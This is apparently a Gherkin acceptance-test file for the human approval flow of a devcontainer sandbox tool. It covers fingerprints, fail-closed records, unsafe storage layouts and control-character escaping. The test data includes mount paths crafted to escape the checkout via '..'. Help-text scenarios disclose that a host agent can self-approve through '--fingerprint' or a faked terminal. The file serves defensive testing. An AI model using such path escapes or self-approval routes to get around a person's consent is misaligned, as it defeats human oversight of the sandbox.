  # or -v, joined by "=" or as the next argument) is read as the whole of its field exactly as a
  # mount's is, so one that leaves the clone through "..", spaces and parentheses included, stays
  # literal and the main clone's approval reads changed.
  # Red first: today each pair of clones shares a fingerprint.
  @slice-102 @ID-APPROVAL-129 @local-engine-fixture
  Scenario Outline: A literal location token is not the location it stands for
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And the devcontainer CLI merges "containerEnv" as {"A": "{root}", "B": "{workspace}", "C": "{root}/x"} of each clone, where {root}, {workspace} and {config} are that clone's own checkout root, container workspace folder and configuration file path
    And a seeded matching approval for the main clone
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "set containerEnv <member> to <text>" to the clone alone
    Then the two fingerprints differ only at "/devcontainer/configuration/containerEnv/<member>"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | member | text                    |
      | A      | "<checkout root>"       |
      | B      | "<workspace folder>"    |
      | C      | "<checkout root>/x"     |
      | A      | "<<checkout root>>"     |
      | B      | "<<workspace folder>>"  |

  @slice-102 @ID-APPROVAL-130 @local-engine-fixture
  Scenario Outline: A link to a place that does not exist binds the place it names
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And each clone's devcontainer.json and merged configuration bind "mounts: type=bind,source={root}/<source>,target=/opt/shared", where {root} is that clone's own checkout root
    And in each clone shared is a link to <first>
    And the person approves the main clone at a terminal
    When doctor inspects the main clone and the clone with "doctor --project {main} --json"
    Then both inspections report the same fingerprint
    And the clone's approval status named by "--project {main}" is "matching"
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "make shared a link to <second>" to the clone alone
    Then the two fingerprints differ only at "/devcontainer/mountSources"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | source              | first                  | second                 |
      | shared              | "{host}/missing/one"   | "{host}/missing/two"   |
      | shared              | "gone/one"             | "gone/two"             |
      | shared/child/deeper | "{host}/missing/one"   | "{host}/missing/two"   |

  @slice-102 @ID-APPROVAL-131 @local-engine-fixture
  Scenario Outline: A run argument's bind source is one whole path to the end of its field
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And the devcontainer CLI merges "runArgs" as ["--mount=type=bind,source={root}/src/lib,target=/opt/lib"] of each clone, where {root} is that clone's own checkout root
    And a seeded matching approval for the main clone
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "write the runArgs <arguments> in both clones" to the clone alone
    Then the two fingerprints differ only at "/devcontainer/configuration/runArgs"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | arguments                                                                    |
      | ["--mount=type=bind,source={root}/a b/../../x,target=/opt/lib"]               |
      | ["--volume={root}/a b/../../x:/opt/lib"]                                      |
      | ["-v={root}/a (b)/../../x:/opt/lib:ro"]                                       |
      | ["--mount","type=bind,source={root}/a b/../../x,target=/opt/lib"]             |
      | ["-v","{root}/a b/../../x:/opt/lib"]                                          |
      | ["--mount=type=bind,\"source={root}/a,b/../../x\",target=/opt/lib"]          |

  # --project belongs before the "--" that ends run's own flags: after it, the flag is the command's
  # own argument and reaches the workload unread.
  @slice-102 @ID-APPROVAL-112 @local-engine-fixture
  Scenario Outline: A project path that is not a valid checkout is a usage error
    Given an approval checkout and isolated host state
    When itos-container runs with "<arguments>"
    Then it exits with code 2
    And its error output says "--project must be the absolute path of a checkout"
    And no approval record or frozen input is produced
    And no engine mutation or image acquisition was attempted
    And the approval checkout and host state are unchanged

    Examples:
      | arguments                                          |
      | doctor --project relative/project                  |
      | approve --project relative/project                 |
      | run --project relative/project -- true             |
      | doctor --project {a folder with no .git}           |
      | approve --project {a folder with no .git}          |
      | run --project {a path that does not exist} -- true |

  @slice-102 @ID-APPROVAL-113 @local-engine-fixture
  Scenario: Approving at a terminal from a clone records the approval under the main clone
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    When approve runs at a terminal in the clone with "approve --project {main}" and receives "y" after the review
    Then the transcript shows all effective settings and the worker's restrictions before exactly one y/N prompt
    And the sole active approval is the exact candidate at generation "1" in the main clone's protected host state
    And the clone's own checkout has no approval record
    And doctor in the main clone without --project reports approval "matching"
    And doctor in a second clone of the same commit with "doctor --project {main}" reports approval "matching"

  # Run's fixtures are slice-98's, as ID-RUN-21 uses them: the fake CLI (features/testdata/devcontainer)
  # answers read-configuration, up and exec, and the local Engine API fixture lists and removes
  # containers by label. The main clone's own configuration was edited after the approval and is
  # never read by this run: only the checkout being run is compared with the stored approval.
  @slice-102 @ID-APPROVAL-114 @local-engine-fixture @linux
  Scenario: Run in a clone with the main clone's approval starts with no prompt on the clone's own checkout
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And a seeded matching approval for the main clone
    And the devcontainer CLI merges "privileged" as true in the main clone alone
    When itos-container runs in the clone with "run --project {main} -- git status"
    Then the devcontainer CLI was called after its read as "up", the check "exec true", then "exec" of "git status" after "--", each with the clone's own project file as --config and the generated file as --override-config
    And every call after the read was run in the clone's own checkout and named the same run label "itos-container.run=<32 lowercase hex digits>"
    And it never prompts or records approval
    And it exits with code 0
    And the main clone's approval remains unchanged

  # The hostile workload of slice-97's threat model edits settings in the checkout it wrote to; the
  # run compares the settings of the checkout it actually runs with the main clone's stored approval,
  # so the edit is in the checkout being run: the clone, or the main clone run by itself. A change
  # in the other, unrun checkout cannot invalidate a match (ID-APPROVAL-114). With no terminal the
  # run ends with exit 77 and the review; no container starts and nothing is recorded.
  @slice-102 @ID-APPROVAL-115 @local-engine-fixture @linux
  Scenario Outline: A changed setting needs a new terminal yes even with the project named
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And a seeded matching approval for the main clone
    And the devcontainer CLI merges "privileged" as true in <where>
    When itos-container runs in <where> with "run --project {main} -- git status"
    Then it exits with code 77
    And its error output says "run.approval-changed"
    And its error output says "needs approval (exit 77)"
    And its standard output shows the review of the independently calculated candidate without a prompt
    And it never prompts or records approval
    And the devcontainer CLI made no call after its read
    And no engine mutation or image acquisition was attempted
    And the main clone's approval remains unchanged

    Examples:
      | where           |
      | the clone alone |
      | the main clone  |

  @slice-102 @ID-APPROVAL-116 @local-engine-fixture
  Scenario: A configuration that uses the workspace base name gets one fingerprint per base name
    Given two clones "main/alpha" and "clone/beta" of the approval checkout in isolated host state
    And the devcontainer CLI substitutes "${localWorkspaceFolderBasename}" with each clone's base name in "containerEnv"
    And a seeded matching approval for the main clone
    When doctor inspects the clone with "doctor --project {main} --json"
    Then the clone's fingerprint differs from the main clone's only at "/devcontainer/configuration/containerEnv/BASE"
    And its approval status is "changed"
    And it exits with code 0

  @slice-102 @ID-APPROVAL-117 @local-engine-fixture
  Scenario: A record written before the location-free settings needs one new approval
    Given an approval checkout and isolated host state
    And a seeded approval written in canonical settings schema 1 with the checkout member
    When itos-container runs with "doctor --json"
    Then doctor reports the independently calculated fingerprint and complete effective settings
    And its effective settings are schema 2 and hold no checkout member
    And its approval status is "changed" and names "itos container approve"
    And the active approval bytes and generation are unchanged

  @slice-4 @ID-APPROVAL-17 @local-engine-fixture
  Scenario: Reverting to superseded settings does not reactivate historical approval
    Given an approval checkout and isolated host state
    And active approval B at generation "2" and a historical approval A at generation "1"
    And the checkout requests settings A
    When itos-container runs with "doctor --json"
    Then doctor reports approval "changed" and names "itos container approve"
    And its current approval generation is "2" and its candidate fingerprint is A
    And the active approval bytes and generation are unchanged

  @slice-4 @ID-APPROVAL-18 @local-engine-fixture
  Scenario Outline: Corrupt or inconsistent active records fail closed
    Given an approval checkout and isolated host state
    And a seeded matching approval with record defect "<defect>"
    When itos-container runs with "doctor --json"
    Then it reports approval problem "approval.state.invalid" with exit 1
    And the approval checkout and host state are unchanged

    Examples:
      | defect                                   |
      | truncated JSON                           |
      | duplicate decoded member                 |
      | unknown schema or member                 |
      | noncanonical JSON bytes                  |
      | invalid generation                       |
      | fingerprint does not hash settings       |
      | project does not hash host and checkout  |
      | settings belong to another effective UID |
      | record larger than 1 MiB                 |
      | record deeper than 32 levels             |

  # Each record is self-consistent, its fingerprint recomputed, so only the rules for what a
  # profile may hold can catch it. None can match a candidate, but a record no approval could have
  # written is invalid state, not a changed setting.
  # Slice-30 accepts no-grant version-3 base profiles; CREDAPPROVAL-04/26 cover them.
  @slice-26 @ID-APPROVAL-50 @local-engine-fixture
  Scenario Outline: A self-consistent record that contradicts its profile fails closed
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com registry.example.org"
    And a seeded matching approval with record defect "<defect>"
    When itos-container runs with "doctor --json"
    Then it reports approval problem "approval.state.invalid" with exit 1
    And the approval checkout and host state are unchanged

    Examples:
      | defect                                  |
      | allowlist names out of byte order       |
      | a repeated allowlist name               |
      | an empty allowlist                      |
      | an allowlist name in upper case         |
      | a wildcard allowlist name               |
      | a single-label allowlist name           |
      | a literal address in the allowlist      |
      | a hexadecimal final allowlist label     |
      | an empty allowlist label                |
      | an allowlist label of 64 bytes          |
      | an allowlist name of 254 bytes          |
      | no allowlist under allowlist-v1         |
      | mode offline under allowlist-v1         |
      | policy version 1 under allowlist-v1     |
      | no proxy image under allowlist-v1       |
      | a proxy image without a digest          |
      | a proxy image with a short digest       |
      | a proxy image with an upper-case digest |
      | a proxy image digest with no name       |
      | profile offline-v1 with mode allowlist  |
      | an allowlist under offline-v1           |
      | a proxy image under offline-v1          |
      | an unknown network profile              |

  # Slice-43's record rules (the block above ID-APPROVAL-61). Each defect keeps the record
  # self-consistent, its fingerprint recomputed, so only valid() can catch it. The first inspection
  # reads a record this binary would write, and fails today, when the member itself is unknown.
  @wip @slice-43 @ID-APPROVAL-70 @local-engine-fixture
  Scenario Outline: A self-consistent record with a checkout socket binding no approval writes fails closed
    Given an approval checkout and isolated host state
    And the approval host offers checkout sockets through kernel answer "ENOSYS" and runtime inventory "runc only"
    And a seeded matching approval at generation "1"
    When itos-container runs with "doctor --json"
    Then its approval status is "matching"
    When the fixture gives the active approval the checkout socket member <member> and doctor runs as JSON
    Then it reports approval problem "approval.state.invalid" with exit 1
    And the active approval bytes and generation are unchanged

    Examples:
      | member                                                    |
      | {"backend":"seccomp"}                                     |
      | {"backend":"Landlock"}                                    |
      | {"backend":"neither"}                                     |
      | {"backend":"neither","late_host_sockets":"unreachable"}   |
      | {"backend":"landlock","late_host_sockets":"reachable"}    |
      | {"backend":"gvisor","late_host_sockets":"reachable"}      |
      | {"backend":"landlock","abi":"9"}                          |
      | {}                                                        |
      | "landlock"                                                |

  @slice-4 @ID-APPROVAL-19 @local-engine-fixture
  Scenario Outline: Approval storage refuses unsafe paths without repairing or following them
    Given an approval checkout and isolated host state
    And approval storage has unsafe layout "<layout>"
    When approve runs without a terminal with the independently calculated exact fingerprint and "--json"
    Then it reports approval problem "approval.state.<failure>" with exit 1
    And every existing state entry and outside target is unchanged
    And no approval record or frozen input is produced

    Examples:
      | layout                                      | failure |
      | XDG_STATE_HOME beneath the checkout          | path    |
      | a symlinked state ancestor                   | path    |
      | itos-container is a symlink                  | path    |
      | approvals project directory is a symlink     | path    |
      | current.json is a symlink                   | path    |
      | current.json is a FIFO                      | unsafe  |
      | current.json has a second hard link         | unsafe  |
      | managed directory mode is 0777              | unsafe  |
      | current.json mode is 0644                   | unsafe  |

  @slice-4 @ID-APPROVAL-20 @local-engine-fixture
  Scenario Outline: Store approval under the selected host state root with private permissions
    Given an approval checkout and isolated host state
    And the child state location is "<location>" with umask "0000"
    When bare approve runs at a terminal and receives "y" after the review
    Then approval storage outcome is "<outcome>" at "<path>" with exit <exit>
    And all created managed directories are owned by the effective UID with mode 0700
    And all created records and locks are owned by the effective UID with mode 0600
    And no approval appears in the checkout or another host-state location

    Examples:
      | location                  | outcome                 | path                                      | exit |
      | absolute XDG_STATE_HOME   | matching                | XDG_STATE_HOME/itos-container              | 0    |
      | unset XDG_STATE_HOME      | matching                | HOME/.local/state/itos-container           | 0    |
      | empty XDG_STATE_HOME      | matching                | HOME/.local/state/itos-container           | 0    |
      | relative XDG_STATE_HOME   | approval.state.location | none                                      | 2    |

  # Linux 5.15/6.1 do not provide fchmodat2. A test-only child returns ENOSYS
  # for that syscall before execing the product; it uses only the temporary
  # checkout/state and synthetic Engine API. Initialization must still pin and
  # check the new inode, including when umask removes every directory permission.
  @slice-4 @ID-APPROVAL-32 @local-engine-fixture
  Scenario Outline: First approval works without fchmodat2 regardless of umask
    Given an approval checkout and isolated host state
    When approve runs at a terminal and receives "y" without fchmodat2 and with umask "<umask>"
    Then it exits with code 0
    And the sole active approval is the exact candidate at generation "1" in protected host state
    And all created managed directories are owned by the effective UID with mode 0700
    And all created records and locks are owned by the effective UID with mode 0600
    And the checkout is unchanged and only approval state was written
    And no engine mutation or image acquisition was attempted

    Examples:
      | umask |
      | 0022  |
      | 0777  |

  @slice-4 @ID-APPROVAL-21 @local-engine-fixture
  Scenario: Concurrent reviews cannot overwrite an approval recorded after their review began
    Given an approval checkout and isolated host state
    And a seeded prior approval at generation "4" with a different application environment and workspace
    When two terminal approvals review generation "4", the first answers yes, then the second answers yes
    Then the first records generation "5" and exits with code 0
    And the second reports "approve.conflict" with exit 1 without another write
    And the only active record is the first process's complete canonical approval

  @slice-4 @ID-APPROVAL-22
  Scenario Outline: Unsafe ownership and failed publication never yield false approval success
    Given an approval store contract fixture with failure "<failure>"
    When the approval store contract attempts to publish a consented replacement
    Then publication reports "<outcome>" and no successful approval result
    And the visible active record is "<visible>"
    And no partial record or outside-target write is visible

    Examples:
      | failure                                  | outcome           | visible                    |
      | managed directory owned by another UID   | state.unsafe      | the prior record           |
      | active file owned by another UID         | state.unsafe      | the prior record           |
      | state parent replaced after pinning      | state.path        | the prior record           |
      | cannot create the private temp file      | state.write       | the prior record           |
      | short write                              | state.write       | the prior record           |
      | temp file fsync fails                     | state.write       | the prior record           |
      | atomic rename fails                      | state.write       | the prior record           |
      | parent fsync fails after rename           | state.write       | a complete old or new record|

  # Frozen-input contracts are tested without implementing or launching run.
  @slice-4 @ID-APPROVAL-23
  Scenario: Frozen input owns the approved bytes independently of future edits and approvals
    Given a matching approval contract fixture for UID "2000" and GID "3000"
    When frozen input A is selected and the caller mutates its inputs and returned buffers before approval B is recorded
    Then the retained frozen input A still contains exactly its original canonical settings and approval identifiers
    And a fresh selection for B returns only B's independently owned canonical bytes
    And neither selection reads checkout data after choosing its approved record

  @slice-4 @ID-APPROVAL-24
  Scenario Outline: Frozen selection rejects missing, changed and superseded approval atomically
    Given an approval contract fixture with selection condition "<condition>"
    When the frozen-input contract selects the requested approval
    Then selection refuses with "<failure>" and returns no frozen input

    Examples:
      | condition                                  | failure    |
      | active record is absent                    | missing    |
      | candidate settings differ                  | changed    |
      | expected generation was superseded         | superseded |
      | active generation changes before final verification | superseded |
      | active record is invalid                   | invalid    |

  # Run observes approval; it cannot acquire it or launch in this slice.
  @slice-4 @ID-APPROVAL-25 @local-engine-fixture
  Scenario Outline: Run blocks unapproved settings and directs the person to approve
    Given an approval checkout and isolated host state
    And approval state is "<state>"
    When itos-container runs with "run -- fixture-workload"
    Then run refuses approval "<reason>" with exit <exit> and names "itos container approve"
    And it never prompts or records approval
    And no engine mutation or image acquisition was attempted
    And the approval checkout and host state are unchanged

    Examples:
      | state                              | reason  | exit |
      | missing                            | missing | 77   |
      | matching only in the checkout       | missing | 77   |
      | changed                            | changed | 77   |
      | historical A with active B          | changed | 77   |
      | invalid                            | invalid | 1    |

  @slice-4 @ID-APPROVAL-26 @local-engine-fixture
  Scenario: Matching approval reaches owned execution without asking again
    Given an approval checkout and isolated host state
    And a local owned foreground Engine API fixture
    And a seeded matching approval at generation "1"
    And the run preflight files are snapshotted
    When itos-container runs with "run -- fixture-workload --json"
    Then run completes the inspected owned foreground worker with exit zero
    And it never prompts or records approval
    And the local foreground journal contains only inspections and owned worker operations
    And the protected run snapshot is exactly the independently calculated approval at generation "1"
    And only protected snapshot intent and public session records were added without chown or checkout changes

  # Slice-97, G5 (see the slice-97 block above): run itself stops for a new or changed fingerprint.
  # JSON comes first and is unchanged: run with --json or an inherited ITOS_JSON=1 still refuses
  # run.json-unsupported (exit 2) before any inspection, CLI call, review or prompt (run.feature's
  # JSON scenarios hold that already). So run is always in plain mode when it reaches approval.
  # When the active approval is missing or changed (the existing run.approval-missing and
  # run.approval-changed outcomes, decided after inspection as today, including the CLI read):
  # - With stdin AND stdout both terminals and no --tty, run shows the same review bare approve shows (all
  #   effective settings, the restrictions, the slice-97 Image, Feature and Lock file lines, and
  #   sorted old-to-new differences), then one y/N prompt read exactly as approve reads it. Yes
  #   publishes the candidate exactly as approve does (re-inspection after consent, generation
  #   compare, durable publication, the same refusals when anything moved), and run then goes on
  #   with that approval's frozen input as if it had been matching. Any other answer, EOF
  #   included, is run.approval-declined, exit 1, with nothing recorded and no engine mutation. The
  #   terminal rule for network and credential grants is satisfied by this same review.
  # - Otherwise run exits 77, a code of its own: it prints that review without the prompt on
  #   standard output, followed by "Approve it at a terminal: itos container approve", and on
  #   standard error the existing run.approval-missing or run.approval-changed line (with its
  #   pointers and without values), ending "; needs approval (exit 77)". Nothing is recorded, no
  #   CLI or engine call follows, and no workload starts. Values are shown on standard output only
  #   because ${localEnv} is unresolved and the record holds no credential value. A workload can
  #   also exit 77 itself; the standard error line tells the two apart, as for exit 75.
  # - run --tty never prompts, whatever its streams are: it hands the terminal to the workload,
  #   and it has acquired both host terminals (raw mode included) before preflight
  #   (run_terminal.feature, ID-RUNTTY-10), where a y/N read would need its own echo and line
  #   handling. A missing or changed approval under --tty takes the exit 77 path above, unchanged
  #   in content, and the review, the guidance and the standard error line are written only
  #   after run has restored each host terminal to its saved state, as every --tty startup
  #   refusal's diagnostic already is. The person approves at a terminal and runs --tty again.
  # An invalid or unsafe record keeps its exit 1 refusal; a matching approval never prompts.
  # Supersession when implementing (feat commit, not this spec): every live scenario that expects
  # run's missing or changed refusal with exit 1, or an empty standard output with it, changes to
  # exit 77 and the printed review: ID-APPROVAL-25's missing, checkout-only, changed and historical
  # rows (its invalid row keeps exit 1), ID-APPROVAL-52, -53 and -54, run.feature's approval rows
  # near "run refuses approval" and its preflight table's run.approval-missing and
  # run.approval-changed rows, credentials-approval.feature's, credentials-policy.feature's and
  # credentials-run.feature's "run refuses approval "changed"" steps, egress.feature's
  # run.approval-changed preflight row, and run_terminal.feature's ID-RUNTTY-10 rows
  # `shared | missing approval | run.approval-missing` and `distinct | missing approval |
  # run.approval-missing`, whose exit column changes from 1 to 77 (rule, terminal restore and
  # every other Then unchanged; nothing in them prompts, by the --tty rule above). The step "run
  # refuses approval ... with exit 1" gains an exit parameter. Name each changed scenario in the
  # feat commit body.
  # NEW steps here: "run runs at a terminal with "<arguments>" and receives "<answer>" after the
  # review" is approvalTerminal for run: stdin and stdout share one PTY, standard error is a
  # separate pipe, and it waits for the prompt or an early exit under the same bounded deadline
  # ("EOF" closes input after the prompt). It sets w.stdout to the PTY transcript, as
  # finishApproval does, and w.stderr to the pipe's bytes. After a "y" it writes the terminal's
  # EOF character, so the workload's forwarded stdin ends as an empty stdin would. "run then
  # completes the inspected owned foreground worker with exit zero" is NEW for that reason: exit
  # 0, empty standard error and localOfflineOwned, without localOfflineSuccess's empty-stdout
  # check, because the review is on the PTY that is also standard output; the transcript step
  # checks what the PTY shows. "its standard output shows the review of the
  # independently calculated candidate without a prompt" is approvalReview's check over standard
  # output, with no y/N anywhere. "it never records approval" is the record half of "it never
  # prompts or records approval", for a run that did prompt. The transcript steps read run's PTY.
  # Red first: today run refuses missing or changed approval with exit 1 and never prompts, so
  # ID-APPROVAL-85 fails at "it exits with code 77", ID-APPROVAL-86 at its first Then (no prompt
  # comes before the early exit) and ID-APPROVAL-87 at the same step.
  @slice-97 @ID-APPROVAL-85 @local-engine-fixture
  Scenario Outline: Run without a review terminal exits 77 and prints the review
    Given an approval checkout and isolated host state
    And the devcontainer CLI merges "privileged" as true
    And approval state is "<state>"
    When itos-container runs with "run -- fixture-workload"
    Then it exits with code 77
    And its standard output shows the review of the independently calculated candidate without a prompt
    And its standard output says "Approve it at a terminal: itos container approve"
    And its error output says "<rule>"
    And its error output says "needs approval (exit 77)"
    And it never prompts or records approval
    And no engine mutation or image acquisition was attempted
    And the approval checkout and host state are unchanged

    Examples:
      | state   | rule                  |
      | missing | run.approval-missing  |
      | changed | run.approval-changed  |

  @slice-97 @ID-APPROVAL-86 @local-engine-fixture
  Scenario: Run at a terminal records approval after a yes and then runs without asking again
    Given an approval checkout and isolated host state
    And a local owned foreground Engine API fixture
    And the devcontainer CLI merges "privileged" as true
    And the run preflight files are snapshotted
    When run runs at a terminal with "run -- fixture-workload" and receives "y" after the review
    Then the transcript shows all effective settings and the worker's restrictions before exactly one y/N prompt
    And the sole active approval is the exact candidate at generation "1" in protected host state
    And run then completes the inspected owned foreground worker with exit zero
    And the protected run snapshot is exactly the independently calculated approval at generation "1"

  @slice-97 @ID-APPROVAL-87 @local-engine-fixture
  Scenario Outline: Run at a terminal that does not get a yes starts nothing
    Given an approval checkout and isolated host state
    And the devcontainer CLI merges "privileged" as true
    When run runs at a terminal with "run -- fixture-workload" and receives "<answer>" after the review
    Then the transcript shows all effective settings and the worker's restrictions before exactly one y/N prompt
    And its error output says "run.approval-declined"
    And it exits with code 1
    And it never records approval
    And no engine mutation or image acquisition was attempted
    And the approval checkout and host state are unchanged

    Examples:
      | answer |
      | n      |
      | EOF    |

  # EGRESS-02/03 supersede the temporary ID-APPROVAL-51 version-2 run gate.
  # A version 1 file is the one request run can compare with an allowlist approval today. The
  # local comparison settles it, so no engine is needed.
  @slice-26 @ID-APPROVAL-52 @local-engine-fixture @linux
  Scenario Outline: An approval for other network settings does not authorize run, and run says what changed
    Given an approval checkout and isolated host state
    And the checkout requests <approved>
    And a seeded matching approval at generation "1"
    And the checkout then requests offline at policy version "1"
    And the run preflight files are snapshotted
    When itos-container runs with "run -- fixture-workload"
    Then the run Engine API journal contains inspection requests only
    And no engine mutation or image acquisition was attempted
    And run refuses approval "changed" with exit 77 and names "itos container approve"
    And its error output says "run.approval-changed"
    And its error output says "run approval changed at <pointers>;"
    And its error output does not say "api.example.com"
    And it never prompts or records approval
    And run preflight has changed no checkout or host state

    Examples:
      | approved                        | pointers                                                                       |
      | the allowlist "api.example.com" | /policy/network/allow, /policy/network/mode, /policy/version, /profile, /proxy |
      | offline at policy version "2"   | /policy/version                                                                |

  @slice-26 @ID-APPROVAL-53 @local-engine-fixture @linux
  Scenario: Run names changed settings without their values
    Given an approval checkout and isolated host state
    And a seeded prior approval at generation "2" with a different application environment and workspace
    And the run preflight files are snapshotted
    When itos-container runs with "run -- fixture-workload"
    Then the run Engine API journal contains inspection requests only
    And run refuses approval "changed" with exit 77 and names "itos container approve"
    And its error output says "run approval changed at /manifest/containerEnv, /manifest/workspaceFolder;"
    And its error output does not say "/workspace/old"
    And its error output does not say "APP"
    And it never prompts or records approval
    And run preflight has changed no checkout or host state

  # The comparison after inspection is the other path to this refusal, and the one a changed
  # digest takes. Slice-27's allowlist runs will use both.
  @slice-26 @ID-APPROVAL-54 @local-engine-fixture @linux
  Scenario: Run names a change it observed through read-only inspection
    Given an approval checkout and isolated host state
    And a seeded matching approval at generation "1"
    And run preflight has engine observation "cached image reports another config digest"
    And the run preflight files are snapshotted
    When itos-container runs with "run -- fixture-workload"
    Then the run Engine API journal contains inspection requests only
    And no engine mutation or image acquisition was attempted
    And run refuses approval "changed" with exit 77 and names "itos container approve"
    And its error output says "run approval changed at /image/id;"
    And it never prompts or records approval
    And run preflight has changed no checkout or host state

  # Cross-command validation and honest help.
  @slice-4 @ID-APPROVAL-27 @local-engine-fixture
  Scenario Outline: Approve reuses strict validation and cannot consent around a failed prerequisite
    Given an approval checkout and isolated host state
    And approval input has prerequisite defect "<defect>"
    When approve runs without a terminal with a well-formed candidate fingerprint as JSON
    Then it reports prerequisite problem "<rule>" with exit <exit> before requesting consent
    And no approval record or frozen input is produced
    And no engine mutation or image acquisition was attempted

    Examples:
      | defect                                    | rule                       | exit |
      | cached image is absent                    | doctor.image.missing       | 3    |
      | daemon identity changes during inspection | doctor.engine.changed      | 1    |
      | checkout root changes during inspection   | doctor.checkout.changed    | 1    |

  # Lifting the version refusal must leave every later stage in place for a version 2 file. The
  # tree step does the looking for frozen input, as it did in ID-POLICY-61, whose absent manifest
  # row moves here: the record step beside it stops once the record is absent.
  @slice-26 @ID-APPROVAL-55 @local-engine-fixture
  Scenario Outline: Approve applies every other prerequisite to a version 2 request
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com"
    And approval input has prerequisite defect "<defect>"
    When approve runs without a terminal with a well-formed candidate fingerprint as JSON
    Then it reports prerequisite problem "<rule>" with exit <exit> before requesting consent
    And no approval record or frozen input is produced
    And the approval checkout and host state are unchanged
    And no engine mutation or image acquisition was attempted

    Examples:
      | defect                                 | rule                 | exit |
      | cached image is absent                 | doctor.image.missing | 3    |
      | the selected manifest is absent        | manifest.missing     | 2    |

  @slice-4 @ID-APPROVAL-28 @local-engine-fixture
  Scenario: Successful approval executes no checkout helpers and exposes no host control mount
    Given an approval checkout and isolated host state
    And executable marker fixtures for Git hooks, fsmonitor, credential helpers, builds and PATH tools
    When bare approve runs at a terminal and receives "y" after the review
    Then the sole active approval is the exact candidate at generation "1" in protected host state
    And no executable marker was created
    And the checkout is unchanged and only approval state was written
    And the approved mount boundary contains only the checkout and excludes host approval and snapshot paths
    And no engine mutation or image acquisition was attempted

  @slice-4 @ID-APPROVAL-29
  Scenario: Approval help explains the human flow and its host-agent limitation
    When itos-container runs with "approve --help"
    Then approval help describes terminal review, changes, y/N, remembered approval and optional exact --fingerprint
    And its standard output says "an agent on the host can approve"
    And its standard output says "faked terminal"
    And its standard output says "what was approved, not who"
    And its standard output says "doctor"
    And it exits with code 0

  @slice-26 @ID-APPROVAL-60
  Scenario: Approval help names both host-agent self-approval routes
    When itos-container runs with "approve --help" and the environment "COLUMNS=200"
    Then its standard output says "an agent on the host can approve offline settings through --fingerprint"
    And its standard output says "or any settings through a faked terminal while unsandboxed"
    And its standard output says "what was approved, not who"
    And it exits with code 0

  # Help wraps to an inherited COLUMNS, so the run names a wide one: a narrow terminal must not
  # fail a correct build.
  @slice-26 @ID-APPROVAL-56
  Scenario Outline: Approval help stops limiting approval to offline settings
    When itos-container runs with "<arguments>" and the environment "COLUMNS=200"
    Then its standard output says "Review and remember exact settings"
    And its standard output does not say "exact offline settings"
    And it exits with code 0

    Examples:
      | arguments      |
      | approve --help |
      | --help         |

  @slice-4 @ID-APPROVAL-30 @local-engine-fixture
  Scenario Outline: JSON never prompts and terminal review safely renders literal values
    Given an approval checkout and isolated host state
    And a literal application environment value contains terminal controls and shell-looking text
    When approve runs at a terminal in "<mode>" with "<consent>"
    Then approval presentation is "<presentation>" with exit <exit>
    And no shell-looking text is executed
    And any stored or JSON settings preserve the exact literal environment value

    Examples:
      | mode                    | consent             | presentation                           | exit |
      | plain                   | y after review      | escaped review before consent          | 0    |
      | --json                  | no fingerprint      | confirmation-required JSON, no prompt   | 1    |
      | inherited ITOS_JSON=1    | no fingerprint      | confirmation-required JSON, no prompt   | 1    |
      | --json                  | exact fingerprint   | terminal-required JSON, no prompt       | 1    |

  @slice-4 @ID-APPROVAL-33 @local-engine-fixture
  Scenario Outline: Terminal approval escapes Unicode controls in current settings and prior differences
    Given an approval checkout and isolated host state
    And approval review contains "<controls>" controls in the "<source>" environment
    When bare approve runs at a terminal and receives "y" after the review
    Then the terminal review escapes "<controls>" controls from the "<source>" environment before consent
    And it exits with code 0
    And the sole active approval is the exact candidate at generation "<generation>" in protected host state
    And any stored or JSON settings preserve the exact literal environment value

    Examples:
      | controls      | source  | generation |
      | C1            | current | 1          |
      | bidirectional | current | 1          |
      | C1            | prior   | 2          |
      | bidirectional | prior   | 2          |

  # A hostile manifest's controls must not reach the terminal while a person consents to a network
  # grant. "Effective settings:" is a new line, so ID-APPROVAL-33 cannot hold it. The step reads all
  # of standard output for raw controls, so the status after the yes is held too, and the prior rows
  # read the /manifest/containerEnv difference, so a review that drops it fails.
  @slice-26 @ID-APPROVAL-58 @local-engine-fixture
  Scenario Outline: Terminal approval of an allowlist escapes Unicode controls in current settings and prior differences
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com"
    And approval review contains "<controls>" controls in the "<source>" environment
    When bare approve runs at a terminal and receives "y" after the review
    Then the terminal review escapes "<controls>" controls from the "<source>" environment before consent
    And it exits with code 0
    And the sole active approval is the exact candidate at generation "<generation>" in protected host state
    And any stored or JSON settings preserve the exact literal environment value

    Examples:
      | controls      | source  | generation |
      | C1            | current | 1          |
      | bidirectional | current | 1          |
      | C1            | prior   | 2          |
      | bidirectional | prior   | 2          |

  @slice-4 @ID-APPROVAL-34 @local-engine-fixture
  Scenario Outline: Plain approval status escapes Unicode controls without changing approved settings
    Given an approval checkout and isolated host state
    And approval review contains "<controls>" controls in the "current" environment
    And a seeded matching approval at generation "1"
    When bare approve runs at a terminal with no answer available
    Then the plain approval status escapes "<controls>" controls and preserves the effective settings
    And it exits with code 0
    And the sole active approval is the exact candidate at generation "1" in protected host state
    And any stored or JSON settings preserve the exact literal environment value

    Examples:
      | controls      |
      | C1            |
      | bidirectional |

  @slice-4 @ID-APPROVAL-35 @local-engine-fixture
  Scenario Outline: Doctor escapes Unicode controls only for plain approval display
    Given an approval checkout and isolated host state
    And the approval candidate contains "<controls>" controls in "<field>"
    When itos-container runs with "doctor"
    Then the plain approval status escapes "<controls>" controls and preserves the effective settings
    And doctor reports approval "missing" and names "itos container approve"
    And it exits with code 0
    And the approval checkout and host state are unchanged
    When itos-container runs with "doctor --json"
